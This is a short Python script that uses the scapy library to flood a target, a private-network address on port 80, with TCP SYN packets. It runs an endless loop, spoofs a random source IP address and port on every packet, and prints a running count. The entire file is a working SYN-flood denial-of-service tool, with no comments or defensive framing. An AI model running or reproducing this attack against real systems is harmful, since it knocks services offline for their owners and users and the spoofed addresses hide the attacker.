from scapy.all import IP, TCP, send
import random

target_ip = "192.168.68.1"
target_port = 80
packet_count = 0

while True:
    src_port = random.randint(1024, 65535)
    src_ip = f"{random.randint(1, 254)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"
    ip = IP(src=src_ip, dst=target_ip)
    SYN = TCP(sport=src_port, dport=target_port, flags="S", seq=random.randint(1000, 9000))
    send(ip / SYN, verbose=0)
    packet_count += 1
    print(f"{packet_count} packets have been sent")